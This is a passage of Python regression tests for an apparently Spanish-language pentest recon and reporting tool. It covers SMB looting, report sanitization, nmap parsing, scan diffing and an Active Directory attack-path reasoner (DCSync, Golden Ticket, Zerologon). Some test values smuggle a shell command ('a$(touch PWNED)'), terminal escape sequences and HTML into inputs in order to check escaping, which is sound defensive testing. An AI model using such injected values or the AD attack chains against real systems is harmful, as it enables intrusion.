        globals()["run_capture"] = _fake_run("  passwords.txt                       A       10  Mon Jan  1 00:00:00 2024\n" + line)
        for share in ("Department Shares", "a$(touch PWNED)"):
            res = _fp("smb", "SMB", [445])
            _smb_spider(res, "10.0.0.1", share, "")
            assert shlex.split(res["next"][0], comments=True)[1] == f"//10.0.0.1/{share}", res["next"]
            globals()["run_capture"], run2 = _fake_run("NT_STATUS_ACCESS_DENIED"), globals()["run_capture"]
            res = _fp("smb", "SMB", [445])
            _loot_share(res, "10.0.0.1", share, ["-N"], None)
            assert shlex.split(res["steps"][-1]["cmd"], comments=True)[1] == f"//10.0.0.1/{share}", res["steps"]
            globals()["run_capture"] = run2
        assert _fs_safe("..") == _fs_safe(".") == "share"
        assert _fs_safe("Department Shares") == "Department_Shares" and _fs_safe(".backup") == ".backup"
    finally:
        globals().update(saved)
        ftplib.FTP, smtplib.SMTP = ftp0, smtp0


def _selftest_informe():
    """Regresiones de consola, HTML, Markdown y permisos de la carpeta de resultados."""
    import contextlib
    import io
    import tempfile

    def _out(fn, *a):
        buf = io.StringIO()
        with contextlib.redirect_stdout(buf):
            fn(*a)
        return buf.getvalue()

    # A igual severidad manda lo que trae comando: si no, el único con «$ …» quedaba plegado el último.
    dns, fp = _fp("dns", "DNS", [53]), _fp("ftp", "FTP", [21])
    dns["findings"] = [("alta", f"DNS: registro interesante {i}") for i in range(13)]
    fp["findings"] = [("alta", "FTP: id_rsa")]
    _attach_cmd(fp, "FTP: id_rsa", ["get id_rsa"])
    wins = quick_wins([dns, fp])
    assert wins[0]["title"] == "FTP: id_rsa" and wins[0]["cmds"], wins[0]
    assert _actionable_cards([("alta", "sin comando")], wins)[0][0] == "FTP: id_rsa"
    fp["findings"].append(("critica", "crítica sin comando"))
    assert quick_wins([dns, fp])[0]["title"] == "crítica sin comando"      # la severidad sigue primero

    # Bytes de control del objetivo: visibles al pintar; datos, tildes y colores propios intactos.
    evil = "Año\x1b]0;x\x07\x1b[2J\u202e\x9b\x00.bak"
    bad = ("\x1b]", "\x1b[2J", "\x07", "\u202e", "\x9b", "\x00")
    fp = _fp("ftp", "FTP\x1b[2J", [21])
    _step(fp, f"curl ftp://h/{evil}", True, "")
    fp["steps"][0]["note"] = evil
    text = f"FTP: fichero {evil}"
    fp["findings"].append(("alta", text + "\n  ★ [critica] fila falsa"))
    text = fp["findings"][0][1]
    _attach_cmd(fp, text, [f"get {evil}"])
    wins = quick_wins([fp])
    assert wins[0]["cmds"] == [f"get {evil}"]          # el enlace hallazgo→comando no se toca
    svc = [{"port": 21, "proto": "tcp", "name": "ftp", "state": "open", "product": evil, "version": "1",
            "extrainfo": "", "banner": evil, "scripts": {}}]
    vuln = [{"product": evil, "version": "1", "ports": [21], "term": "x", "known": False, "exploits": [
        {"edb": "1", "title": "t", "sev": "alta", "platform": "linux", "codes": "", "verified": False}]}]
    cve = [{"product": evil, "version": "1", "ports": [21], "term": "x", "cves": [
        {"id": "CVE-0000-0000", "sev": "alta", "score": None, "desc": "d", "status": "en_rango"}]}]
    red = globals()["C_RED"]
    sgr = globals()["_OWN_SGR"]
    try:
        globals()["C_RED"], globals()["_OWN_SGR"] = "\x1b[31m", sgr | {"\x1b[31m"}
        outs = [_out(render_footprint, [fp]), _out(render_quick_wins, wins),
                _out(print_run_summary, "10.0.0.1", "", Path("/no/existe"), svc, {}, [fp], None, 1),
                _out(render_vulns, vuln), _out(render_cves, cve), _out(warn, f"{red}ojo\x1b[31m {evil}")]
        with tempfile.TemporaryDirectory() as td:
            pa, pb = Path(td) / "a.json", Path(td) / "b.json"
            pa.write_text(json.dumps({"target": "h", "ports": [], "findings": []}), encoding="utf-8")
            pb.write_text(json.dumps({"target": "h", "ports": [svc[0]],
                                      "findings": [{"sev": "alta", "text": evil}]}), encoding="utf-8")
            outs.append(_out(_run_diff, str(pa), str(pb)).replace(_ANSI_RE.sub("", BANNER), "").replace(BANNER, ""))
    finally:
        globals()["C_RED"], globals()["_OWN_SGR"] = red, sgr
    args = ("10.0.0.1", svc, {}, [fp], vuln, [], {}, [], None, "hoy")
    outs += [build_html(*args, cves=cve), build_markdown(*args, cves=cve)]
    for i, o in enumerate(outs):
        assert not any(b in o for b in bad), (i, [b for b in bad if b in o])
        assert "Año" in o or i == 2, i
    assert "\x1b[31m" in outs[0] and "\x1b[31m ojo" not in outs[5] and "ojo\x1b[31m Año\\x1b]0;x" in outs[5]
    assert not any(ln.lstrip().startswith("★ [critica] fila falsa") for ln in outs[0].split("\n"))
    assert _vis_ctrl("a\tb\r\nc") == "a\tb\nc"
    assert _vis_ctrl(HTML_CSS) == HTML_CSS and _vis_ctrl(HTML_JS) == HTML_JS

    # report.md: nada del objetivo mete HTML ni viñetas fuera de un code-span.
    x = "<img src=x>\n- falso"
    fp = _fp("web", x, [80])
    fp["findings"].append(("alta", x))
    wins_md = build_markdown(
        "10.0.0.1", [], {}, [fp],
        [{"product": x, "version": x, "ports": [80], "exploits": [
            {"edb": "1", "title": x, "sev": "alta", "platform": x, "codes": x, "verified": False}]}],
        [], {80: [{"status": 200, "path": x, "redir": x, "length": 1}],
             x: [{"status": 200, "path": "a", "length": 1}]},
        [(x, [{"status": 200, "host": x, "length": 1}])], None, "hoy",
        cves=[{"product": x, "version": x, "ports": [80], "cves": [
            {"id": "CVE-0000-0000", "sev": "alta", "score": None, "desc": x, "status": "en_rango"}]}])
    plain = re.sub(r"`[^`\n]*`", "", wins_md)
    assert "<img" not in plain and "\n- falso" not in plain, plain

    # Lo que no se comprobó o no aplica no puntúa en ATT&CK, y no es «confirmado».
    for t in ("Password spraying: no hay usuarios AD descubiertos (ad_users.txt vacío) → nada que rociar.",
              "SSH: el servidor NO admite autenticación por contraseña → el brute por SSH no aplica aquí",
              "DC detectado pero SIN sesión anónima (null/guest no entran)",
              "DC detectado; no se pudo comprobar la sesión anónima (timeout)"):
        assert _mitre_tags([("info", t)]) == [], t
    assert _confidence_for("info", "DC detectado; no se pudo comprobar la sesión anónima") == "inferido"
    for t in ("Kerberos: 2 cuenta(s) AS-REP roastables (PARCIAL — kerbrute ABORTÓ; el pase NO se completó)",
              "SMB: Pwn3d! en el spray pero no se pudo extraer la credencial", "SMB: signing NO requerido",
              "SMTP: AUTH ofrecido SIN STARTTLS"):
        assert _mitre_tags([("info", t)]), t

    # Impresión/PDF: tema claro y sin el botón ☰ (.js .navbtn gana a .navbtn a secas).
    pr = HTML_CSS[HTML_CSS.index("@media print"):HTML_CSS.index("@media(max-width:620px)")]
    assert ".js .navbtn{display:none}" in pr and "--fg:#111" in pr and "--bg:#fff" in pr

    # Filtro por teclado (botones) y aviso cuando no queda nada.
    fp = _fp("x", "X", [1])
    fp["findings"].append(("alta", "algo"))
    h = build_html("10.0.0.1", [], {}, [fp], None, [], {}, [], None, "hoy")
    assert '<button type="button" class="sevchip"' in h and 'id="nomatch"' in h
    assert 'id="filter" aria-label=' in h and 'aria-label="copiar comando"' in _copy_btn("id")

    # sudo: no se siguen symlinks ni se regala un --outdir ajeno ya existente.
    calls = []
    saved = {n: globals()[n] for n in ("_real_user_ids", "_real_home", "_CREATED_OUTDIRS")}
    chown = getattr(os, "chown", None)
    try:
        with tempfile.TemporaryDirectory() as td:
            top = Path(td).resolve()
            home, other = top / "home", top / "opt"
            for d in (home / "htb" / "ip", other / "ip"):
                d.mkdir(parents=True)
            os.chown = lambda p, u, g, follow_symlinks=True: calls.append((Path(p), follow_symlinks))
            globals()["_real_user_ids"] = lambda: (1234, 1234)
            globals()["_real_home"] = lambda ids: home
            globals()["_CREATED_OUTDIRS"] = set()
            for fn in (chown_dirs, chown_results):
                calls.clear()
                fn(other / "ip")
                assert other / "ip" in [c[0] for c in calls] and other not in [c[0] for c in calls]
                assert not any(follow for _p, follow in calls)
                fn(home / "htb" / "ip")
                assert home / "htb" in [c[0] for c in calls] and home not in [c[0] for c in calls]
                globals()["_CREATED_OUTDIRS"].add(other)        # lo creó este run: sí se entrega
                calls.clear()
                fn(other / "ip")
                assert other in [c[0] for c in calls]
                globals()["_CREATED_OUTDIRS"].clear()
    finally:
        globals().update(saved)
        if chown:
            os.chown = chown
        else:
            del os.chown


def _selftest_parsers():
    """Regresiones de salidas de NetExec, LDIF, linPEAS/winPEAS y comandos sugeridos."""


def _selftest_impl():
    import tempfile

    def _nxl(mod, msg, proto_port="445", host="DC01"):
        """Línea con el formato REAL del logger de nxc (nxc/logger.py v1.5.1): nombre del módulo en
        MAYÚSCULAS, cortado a 8 car. + '...' si mide más de 11, luego IP, puerto, host y mensaje."""
        n = mod.upper()
        n = n[:8] + "..." if len(n) > 11 else n
        return f"{n:<11} 10.10.11.222    {proto_port:<6} {host:<16} {msg}"
    with tempfile.NamedTemporaryFile("w", suffix=".xml", delete=False) as f:
        f.write(SELFTEST_XML.replace("open/>", "open/>&#x1;"))          # cuela un char inválido
        tmp = f.name
    parsed = parse_nmap_xml(tmp)
    os.unlink(tmp)
    assert parsed is not None, "el char inválido petó el parseo"
    ports, host = parsed["ports"], parsed["host"]
    assert sorted(p["port"] for p in ports) == [22, 80, 445, 31337]      # 'closed' fuera
    assert host["smb-os-discovery"].startswith("OS: Windows")            # host scripts OK
    assert version_str(next(p for p in ports if p["port"] == 22)) == "OpenSSH 7.6p1 (Ubuntu)"
    assert parse_nmap_xml("/no/existe.xml") is None                      # fichero ausente → None

    # #1: _nmap_finished_exit lee exit= de <runstats><finished> — 'success' = limpio, 'error' =
    # nmap cortado (→ informe PARCIAL); None cuando no se puede saber (nunca un falso 'parcial').
    def _wx(_xml):
        with tempfile.NamedTemporaryFile("w", suffix=".xml", delete=False) as _f:
            _f.write(_xml)
            return _f.name
    _okx = _wx('<nmaprun><runstats><finished exit="success"/></runstats></nmaprun>')
    _errx = _wx('<nmaprun><runstats><finished exit="error" errormsg="cut"/></runstats></nmaprun>')
    _nofx = _wx('<nmaprun><host></host></nmaprun>')
    assert _nmap_finished_exit(_okx) == "success"
    assert _nmap_finished_exit(_errx) == "error"
    assert _nmap_finished_exit(_nofx) is None            # sin <finished>: no se sabe → None
    assert _nmap_finished_exit("/no/existe.xml") is None
    for _p in (_okx, _errx, _nofx):
        os.unlink(_p)
    # #2/#3: _scan_meta_footprint anota SIEMPRE el tipo de escaneo (info); 'flapping' y Fase 2
    # truncada solo cuando los hay. Todo SOLO LECTURA sobre lo que nmap ya reportó.
    _sm = _scan_meta_footprint("10.0.0.9", missing=[3389, 8080], fase2_truncada=True)
    assert _sm and _sm["proto"] == "scan" and _sm["phase"] == "scanmeta" and _sm["ports"] == []
    assert any(s == "info" and "tipo efectivo" in t for s, t in _sm["findings"])     # #3
    assert any("flapping" in t and "3389" in t and "8080" in t for _, t in _sm["findings"])  # #2
    assert any("INCOMPLETO" in t for _, t in _sm["findings"])                        # #1
    _sm2 = _scan_meta_footprint("10.0.0.9")              # sin flapping ni truncado
    assert _sm2 and len(_sm2["findings"]) == 1 and _sm2["findings"][0][0] == "info"  # solo el tipo
    # el footprint sintético renderiza sin romper en HTML/MD aunque no tenga puertos
    assert "Escaneo / cobertura" in build_html("10.0.0.9", [], {}, [_sm], [], [], {}, [], None, "2026-01-01 00:00")

    # _coverage_ledger — "ausente ≠ limpio": lista lo que NO se comprobó (otro footprint meta, puro).
    _covweb = [{"port": 80, "proto": "tcp", "name": "http", "product": "", "version": "",
                "extrainfo": "", "tunnel": "", "banner": "", "scripts": {}}]
    _cov = _coverage_ledger(_covweb, has_creds=False, crawl=False, nikto=False, cms_scan=False,
                            nuclei=False, fuzz=False, udp=False)
    assert _cov and _cov["proto"] == "coverage" and _cov["phase"] == "coverage"   # footprint meta
    _covtxt = " ".join(t for _s, t in _cov["findings"])
    # con web + todo opt-in OFF + sin creds salen TODOS los huecos (web + UDP + autenticado)
    assert "ausente ≠ limpio" in _covtxt and "--crawl" in _covtxt and "--nikto" in _covtxt
    assert "--cms-scan" in _covtxt and "--nuclei" in _covtxt and "--no-fuzz" in _covtxt
    assert "UDP" in _covtxt and "AUTENTICADO" in _covtxt
    assert all(_s == "info" for _s, _t in _cov["findings"])   # cobertura es siempre info, no infla score
    # todo lo relevante cubierto (web incluida) → sin huecos → sin ledger
    assert _coverage_ledger(_covweb, has_creds=True, crawl=True, nikto=True, cms_scan=True,
                            nuclei=True, fuzz=True, udp=True) is None
    # sin web: las fases web no aplican; con UDP hecho y creds → nada que señalar
    assert _coverage_ledger([], has_creds=True, crawl=False, nikto=False, cms_scan=False,
                            nuclei=False, fuzz=False, udp=True) is None
    # sin web pero sin UDP → solo el hueco UDP (no aparecen los de web)
    _covudp = _coverage_ledger([], has_creds=True, crawl=False, nikto=False, cms_scan=False,
                               nuclei=False, fuzz=False, udp=False)
    _covudptxt = " ".join(t for _s, t in _covudp["findings"]) if _covudp else ""
    assert _covudp and "UDP" in _covudptxt and "--crawl" not in _covudptxt and "AUTENTICADO" not in _covudptxt
    # el ledger se agrega/renderiza por la vía normal de footprints
    assert "qué NO se comprobó" in build_html("10.0.0.9", [], {}, [_cov], [], [], {}, [], None, "2026-01-01 00:00")

    # ── Reasoner de caminos AD (v2.12.0): grafo + Dijkstra + meta-footprint "Camino a Domain Admin" ──
    # DCSync con credencial → authed→krbtgt→DA (2 pasos, coste 1): la cadena canónica.
    _adg = _ad_attack_graph([("critica", "AD (cred jon): DCSync viable — «jon» tiene DS-Replication-Get-Changes-All sobre el dominio")], "10.0.0.5")
    assert any(e["tech"] == "dcsync" for e in _adg["edges"]) and any(e["tech"] == "golden" for e in _adg["edges"])
    _p = _ad_shortest_path(_adg, {"anon", "authed"})
    assert _p and [e["tech"] for e in _p] == ["dcsync", "golden"]   # krbtgt→DA gratis tras DCSync
    _adf = _ad_path_footprint([("critica", "AD (cred jon): DCSync viable — tiene DS-Replication-Get-Changes-All")], "10.0.0.5", has_creds=True)
    assert _adf and _adf["proto"] == "adpath" and _adf["phase"] == "adpath"
    assert any(s == "critica" and "Camino a Domain Admin en 2 paso" in t for s, t in _adf["findings"])
    assert _adf["_cmd_for"]   # cada paso lleva su comando colgado por _attach_cmd
    # Zerologon anónimo → anon→DA en 1 paso, sin credenciales.
    _z = _ad_path_footprint([("critica", "SMB: Zerologon (CVE-2020-1472, CVSS 10.0) — el DC es VULNERABLE")], "10.0.0.5", has_creds=False)
    assert _z and any("en 1 paso" in t and "acceso anónimo" in t for s, t in _z["findings"] if s == "critica")
    # Camino MÁS CORTO: Zerologon (anon, coste 1) gana a noPac (authed, coste 2) aunque haya credencial.
    _both = [("critica", "SMB: Zerologon ... VULNERABLE"), ("critica", "SMB (cred u): ¡noPac! DC vulnerable a CVE-2021-42278/42287")]
    _pp = _ad_shortest_path(_ad_attack_graph(_both, "10.0.0.5"), {"anon", "authed"})
    assert _pp and [e["tech"] for e in _pp] == ["zerologon"] and sum(e["weight"] for e in _pp) == 1
    # Precisión de reglas (no falsos positivos): la nota de MAQ menciona "noPac" pero NO es "¡noPac".
    assert not any(e["tech"] == "nopac" for e in _ad_attack_graph([("alta", "AD: MachineAccountQuota = 10 — precondición de noPac/RBCD/Shadow Credentials")], "10.0.0.5")["edges"])
    # La nota de signing dice "(relay reflexivo)" en minúsculas: NO debe disparar el crítico combinado.
    assert not any(e["tech"] == "relay_reflexivo" for e in _ad_attack_graph([("media", "SMB: signing NO requerido — ... (relay reflexivo) ...")], "10.0.0.5")["edges"])
    # Solo AS-REP sin credencial: hay arista (anon→authed) pero NO cadena completa a DA → progreso parcial honesto.
    _ar = _ad_path_footprint([("alta", "Kerberos: 2 cuenta(s) SIN pre-auth (AS-REP roastables, hash crackeable sin credenciales)")], "10.0.0.5", has_creds=False)
    assert _ar and not any(s == "critica" for s, _ in _ar["findings"])
    assert any("no hay una cadena COMPLETA" in t and "AS-REP" in t for _s, t in _ar["findings"])
    # Sin hallazgos AD → sin footprint.
    assert _ad_path_footprint([("media", "HTTP 80: cabecera X ausente")], "10.0.0.5", has_creds=True) is None
    # Determinismo (drift-lock): dos llamadas idénticas dan el mismo camino.
    assert [e["tech"] for e in _ad_shortest_path(_ad_attack_graph(_both, "10.0.0.5"), {"anon", "authed"})] == \
           [e["tech"] for e in _ad_shortest_path(_ad_attack_graph(_both, "10.0.0.5"), {"anon", "authed"})]
    # Determinismo ENTRE PROCESOS (desempate por nombre de nodo, no por orden del set): dos caminos
    # de IGUAL coste desde orígenes distintos — Zerologon (anon→DA, coste 1) y MSOL (authed→DA,
    # coste 1) — deben resolverse SIEMPRE al origen 'anon' (a < au), sin depender del orden del set
    # `starts` ni de la aleatorización de hash. Antes el empate lo decidía el orden de inserción.
    _tie = [("critica", "SMB: Zerologon ... VULNERABLE"),
            ("critica", "MSOL/Entra ID Sync: credencial en claro extraída del localDB del Sync Server — «MSOL_a1b2»")]
    _ptie = _ad_shortest_path(_ad_attack_graph(_tie, "10.0.0.5"), {"anon", "authed"})
    assert _ptie and _ptie[0]["src"] == "anon" and [e["tech"] for e in _ptie] == ["zerologon"]
    # Anti-falso-positivo (BUG encontrado en revisión v2.12.0): un resumen de searchsploit sobre un
    # producto cuyo nombre contiene "Sync Server" (p. ej. «GoodSync Server») NO debe fabricar una
    # arista msol ni un "Camino a Domain Admin" crítico. (El reasoner además solo recibe hallazgos de
    # footprints, no resúmenes de searchsploit/NSE — ver el call site; esto fija la regla en sí.)
    _fp_noise = [("media", "GoodSync Server 2.1: 3 exploits en exploit-db (peor: media; EDB-123…) — verificar")]
    assert not any(e["tech"] == "msol" for e in _ad_attack_graph(_fp_noise, "10.0.0.5")["edges"])
    assert _ad_path_footprint(_fp_noise, "10.0.0.5", has_creds=True) is None
    # Regresión FP: la arista Zerologon exige el texto real del hallazgo ("…VULNERABLE"), no el token
    # suelto — un PRINCIPAL AD llamado "Zerologon" (p. ej. enumerado por kerbrute) NO debe fabricar un
    # camino crítico anon→DA. El hallazgo real (que sí contiene VULNERABLE) sigue disparando la arista.
    _zfp = [("media", "Kerberos: 1 usuario(s) AD válidos por kerbrute (users.txt): Zerologon")]
    assert not any(e["tech"] == "zerologon" for e in _ad_attack_graph(_zfp, "10.0.0.5")["edges"])
    assert _ad_path_footprint(_zfp, "10.0.0.5", has_creds=False) is None
    assert any(e["tech"] == "zerologon" for e in _ad_attack_graph(
        [("critica", "SMB: Zerologon (CVE-2020-1472, CVSS 10.0) — el DC es VULNERABLE")], "10.0.0.5")["edges"])
    # El meta-footprint se renderiza por la vía normal (HTML).
    assert "Camino a Domain Admin" in build_html("10.0.0.5", [], {}, [_adf], [], [], {}, [], None, "2026-01-01 00:00")
    # Diagrama Mermaid del camino (solo report.md): el footprint adpath guarda la ruta en '_adpath'.
    _mmd = _ad_path_mermaid(_adf.get("_adpath"))
    assert _mmd and _mmd[0] == "```mermaid" and _mmd[1] == "flowchart LR" and _mmd[-1] == "```"
    assert any("DCSync" in ln and "krbtgt" in ln for ln in _mmd)          # arista authed→krbtgt
    assert any("Golden Ticket" in ln and "Domain Admin" in ln for ln in _mmd)   # arista krbtgt→DA
    assert _ad_path_mermaid(None) == [] and _ad_path_mermaid([]) == []    # sin camino → sin bloque
    # El bloque Mermaid aparece en report.md (no en el HTML), con el camino dibujado.
    _mdrep = build_markdown("10.0.0.5", [], {}, [_adf], [], [], {}, [], None, "2026-01-01 00:00")
    assert "```mermaid" in _mdrep and "Diagrama del camino a Domain Admin" in _mdrep
    assert "_adpath" not in _mdrep   # la clave interna no se filtra al texto del informe

    # --- --diff entre escaneos (ROADMAP 3.3): núcleo puro _diff_scans / _diff_load ---
    _prev_scan = {
        "target": "10.0.0.9", "generated": "2026-01-01 00:00",
        "ports": [
            {"port": 22, "proto": "tcp", "name": "ssh", "product": "OpenSSH", "version": "8.9"},
            {"port": 445, "proto": "tcp", "name": "microsoft-ds", "product": "Samba", "version": "4.15"},
        ],
        "findings": [
            {"sev": "media", "text": "SMB: firma no obligatoria"},
            {"sev": "alta", "text": "FTP: login anonimo permitido"},
        ],
        "posture": {"score": 70},
    }
    _cur_scan = {
        "target": "10.0.0.9", "generated": "2026-02-01 00:00",
        "ports": [
            {"port": 22, "proto": "tcp", "name": "ssh", "product": "OpenSSH", "version": "9.6"},   # versión cambia
            {"port": 445, "proto": "tcp", "name": "microsoft-ds", "product": "Samba", "version": "4.15"},  # igual
            {"port": 8080, "proto": "tcp", "name": "http", "product": "nginx", "version": "1.25"},  # nuevo
        ],
        "findings": [
            {"sev": "critica", "text": "SMB: firma no obligatoria"},   # misma clave, sev sube media→critica
            {"sev": "info", "text": "HTTP 8080: cabecera X ausente"},  # nuevo
        ],
        "posture": {"score": 59},
    }
    _dc = _diff_scans(_prev_scan, _cur_scan)
    assert [p["port"] for p in _dc["ports_added"]] == [8080]
    assert _dc["ports_removed"] == []
    assert [(a["port"], a["version"], b["version"]) for a, b in _dc["ports_changed"]] == [(22, "8.9", "9.6")]
    assert ("info", "HTTP 8080: cabecera X ausente") in _dc["findings_added"]
    assert ("alta", "FTP: login anonimo permitido") in _dc["findings_removed"]
    assert ("SMB: firma no obligatoria", "media", "critica") in _dc["findings_resev"]
    assert _dc["posture_prev"] == 70 and _dc["posture_cur"] == 59
    assert not _diff_is_empty(_dc)
    # Idéntico consigo mismo → sin cambios en nada.
    assert _diff_is_empty(_diff_scans(_prev_scan, _prev_scan))
    # Orden estable con VARIOS elementos (no un único elemento trivialmente igual): puertos por
    # (proto, número) → tcp antes que udp, y dentro de tcp por número.
    _multi = _diff_scans({"ports": [], "findings": []},
                         {"ports": [{"port": 8080, "proto": "tcp"}, {"port": 22, "proto": "tcp"},
                                    {"port": 53, "proto": "udp"}], "findings": []})
    assert [(p["port"], p["proto"]) for p in _multi["ports_added"]] == [(22, "tcp"), (8080, "tcp"), (53, "udp")]
    # Hallazgos añadidos ordenados por severidad (critica < media < info).
    _mf = _diff_scans({"findings": []},
                      {"findings": [{"sev": "info", "text": "i"}, {"sev": "critica", "text": "c"},
                                    {"sev": "media", "text": "m"}]})
    assert [t for _, t in _mf["findings_added"]] == ["c", "m", "i"]
    # Un puerto que solo cambia en un campo NO comparado (banner) no se marca como cambiado.
    assert _diff_scans(
        {"ports": [{"port": 80, "proto": "tcp", "name": "http", "banner": "x"}]},
        {"ports": [{"port": 80, "proto": "tcp", "name": "http", "banner": "y"}]})["ports_changed"] == []
    # 22 (int) y '22' (str) son EL MISMO puerto: ni añadido ni quitado (regresión identidad int/str).
    _idk = _diff_scans({"ports": [{"port": 22, "proto": "tcp", "name": "ssh"}]},
                       {"ports": [{"port": "22", "proto": "tcp", "name": "ssh"}]})
    assert _idk["ports_added"] == [] and _idk["ports_removed"] == []
    # Robustez: cargador tolera ruta inexistente; dicts vacíos → sin cambios (no revienta).
    _dl, _dmsg = _diff_load("/no/existe/findings.json")
    assert _dl is None and "no existe" in _dmsg
    assert _diff_is_empty(_diff_scans({}, {}))
    # JSON malformado/parcial NO revienta (ports/findings a null, no-lista o con entradas no-dict;
    # posture sin score numérico) — regresión del crash en los comprehensions/la resta sin guardas.
    for _bad in ({"ports": None}, {"ports": [None]}, {"ports": ["22"]}, {"ports": "xy"},
                 {"findings": None}, {"findings": [None]}, {"findings": "x"},
                 {"posture": {"score": "70"}}, {"posture": []}, {"posture": {"score": True}}):
        _bd = _diff_scans(_bad, {})
        assert _diff_is_empty(_bd) and _bd["posture_prev"] is None
    # Dos posture con score NO numérico → ambos None → --diff salta la línea en vez de restar strings.
    _ds = _diff_scans({"posture": {"score": "70"}}, {"posture": {"score": "59"}})
    assert _ds["posture_prev"] is None and _ds["posture_cur"] is None

    def fake(product="", version="", extrainfo="", name="http", port=80, tunnel="", banner="", **sc):
        return {"product": product, "version": version, "extrainfo": extrainfo,
                "name": name, "port": port, "tunnel": tunnel, "banner": banner, "scripts": sc}
    assert ".aspx" in guess_extensions(fake(product="Microsoft IIS httpd"))
    lamp = guess_extensions(fake(product="Apache httpd", extrainfo="(Ubuntu)",
                                 **{"http-headers": "X-Powered-By: PHP/7.4"}))
    assert ".php" in lamp and ".cgi" in lamp and ".aspx" not in lamp
    assert ".jsp" in guess_extensions(fake(product="Apache Tomcat"))
    assert guess_extensions(fake()).startswith(".html,.txt")
    # #8: con banner de nmap genérico/vacío pero whatweb que SÍ fingerprinteó el stack, se añaden
    # las extensiones correctas (antes el fuzzer solo probaba .html/.txt).
    assert ".aspx" in guess_extensions(fake(), "ASP.NET MVC, Microsoft-IIS/10.0, Cookies[ASPXAUTH]")
    assert ".php" in guess_extensions(fake(), "PHP/8.1.2, WordPress")
    assert guess_extensions(fake(), "") == guess_extensions(fake())   # sin whatweb: igual que antes
    assert norm_ext("php,txt") == ".php,.txt" and norm_ext(".asp,aspx") == ".asp,.aspx"
    assert discover_domains(ports, host) == ["dc01.inlanefreight.htb"]
    # discover_domains: sin truncar por TLD y con dominios AD de TLD no 'de laboratorio'
    def _dd(sc="", ex=""):
        return discover_domains([{"scripts": {"x": sc}, "banner": "", "extrainfo": ex}], {})
    assert _dd("dc1.corp.com is up") == []                                     # antes: 'dc1.corp' (truncado)
    assert _dd("DNS_Computer_Name: dc1.corp.com") == ["dc1.corp.com"]          # TLD real: solo por campo de AD
    # nombres ajenos al objetivo en texto libre (cabeceras, enlaces de NSE) NO son dominios detectados
    assert _dd("http-generator: WordPress 5.8 https://wordpress.org/\nreport to https://nmap.org/x\n"
               "see https://go.microsoft.com/fwlink emailAddress=admin@apachefriends.org") == []
    assert _dd("Domain name: oscp.exam\nFQDN: dc01.oscp.exam") == ["dc01.oscp.exam", "oscp.exam"]
    assert _dd("DNS_Domain_Name: secura.yzx") == ["secura.yzx"]                # TLD fuera de la lista: por campo
    assert _dd(ex="Domain: sequel.htb0., Site: Default") == ["sequel.htb"]     # extrainfo de LDAP con sufijo '0.'
    assert _dd("Domain: WORKGROUP") == []                                      # un workgroup no es un dominio
    assert base_domain("dc01.inlanefreight.htb") == "inlanefreight.htb"
    assert base_domain("www.hostgator.com.br") == "hostgator.com.br"   # ccTLD de 2º nivel
    assert base_domain("hostgator.com.br") == "hostgator.com.br"       # idempotente
    assert base_domain("foo.example.co.uk") == "example.co.uk"
    assert base_domain("example.com") == "example.com"                 # TLD normal, sin tocar

    # _pick_ad_domain (dominio AD para Fase 5d, bloque AD, relleno de 'DOMINIO' y spray):
    # -D explícito > apex descubierto en el objetivo > --vhost / FQDN del objetivo (#G4).
    assert _pick_ad_domain(["corp.local", "dc01.corp.local"], None) == "corp.local"
    assert _pick_ad_domain([], "oscp.exam") == "oscp.exam"                          # sin nada descubierto
    assert _pick_ad_domain([], "dc01.medtech.com") == "medtech.com"                 # objetivo dado por FQDN
    assert _pick_ad_domain(["dc01.oscp.exam"], "dc01.oscp.exam") == "oscp.exam"     # antes: None
    assert _pick_ad_domain([], "10.0.0.5") is None and _pick_ad_domain([], None) is None
    assert _pick_ad_domain(["dc01.inlanefreight.htb"], None) is None                # sin apex: no inventa uno
    # -D manda aunque se haya descubierto otro apex (p. ej. el CN de un certificado ajeno)
    assert _pick_ad_domain(["dc01.inlanefreight.htb", "inlanefreight.htb"], "oscp.exam", "oscp.exam") == "oscp.exam"
    # --vhost (vhost web sin relación con AD) NO pisa el dominio AD descubierto
    assert _pick_ad_domain(["corp.local"], "dev.tienda.com") == "corp.local"
    assert _pick_ad_domain([], None, "DC01.Medtech.Com.") == "medtech.com"          # normaliza
    assert WORDLIST_ALWAYS not in pick_wordlists(None, "quick", add_always=False)
    if Path(WORDLIST_ALWAYS).is_file():
        assert WORDLIST_ALWAYS in pick_wordlists(None, "quick")        # por defecto sí se añade
    assert _BAD_XML.sub("", "a&#x1;b") == "ab"                          # char-ref inválida fuera
    hl = highlight(ports, host)
    assert any("robots" in lbl for lbl, _ in hl)

    # Clasificación de protocolos
    assert classify(fake(name="microsoft-ds", port=445)) == "smb"
    assert classify(fake(name="", port=21)) == "ftp"
    assert classify(fake(name="unknown", port=30021, banner="220 ProFTPD Server (Internal FTP)")) == "ftp"  # puerto no estándar → por banner
    assert classify(fake(name="", port=40022, banner="SSH-2.0-OpenSSH_8.2p1")) == "ssh"
    # Regresión: un banner SMTP con 'ftp' como SUBSTRING del hostname (no el demonio) no debe
    # clasificarse como FTP solo por el fallback genérico "220 + 'ftp' en cualquier parte" —
    # el chequeo de SMTP (token menos ambiguo: 'esmtp'/'smtp') va ANTES de ese fallback.
    assert classify(fake(name="unknown", port=2525, banner="220 mail-ftp01.example.com ESMTP Postfix")) == "smtp"
    assert classify(fake(name="unknown", port=30021, banner="220 ftp server ready")) == "ftp"  # pero un FTP real SIGUE siendo FTP
    assert classify(fake(name="domain", port=53)) == "dns"
    assert classify(fake(name="", port=2049)) == "nfs"
    assert classify(fake(name="", port=161)) == "snmp"
    assert classify(fake(name="imap", port=143)) == "imap"
    assert classify(fake(name="redis", port=6379)) == "redis"
    assert classify(fake(name="", port=389)) == "ldap"
    assert classify(fake(name="rsync", port=873)) == "rsync"
    assert classify(fake(name="wsman", port=5985)) == "winrm"
    assert classify(fake(name="", port=5986)) == "winrm"
    assert classify(fake(name="ssh", port=22)) == "ssh"
    assert classify(fake(name="ms-wbt-server", port=3389)) == "rdp"
    assert classify(fake(name="vnc", port=5900)) == "vnc"
    assert classify(fake(name="", port=5901)) == "vnc"
    assert classify(fake(name="msrpc", port=135)) == "msrpc"
    assert classify(fake(name="ms-sql-s", port=1433)) == "mssql"      # SQL Server (la BD)
    assert classify(fake(name="ms-sql-m", port=1434)) is None         # SQL Browser (udp), NO es la BD
    assert _ONESIXTYONE_RE.findall("10.0.0.1 [backup] Linux NIXHARD x86_64\n10.0.0.1 [public] foo") == ["backup", "public"]
    assert classify(fake(name="exec", port=512)) == "rservices"
    assert classify(fake(name="login", port=513)) == "rservices"
    assert classify(fake(name="", port=514)) == "rservices"
    assert classify(fake(name="http", port=80)) is None
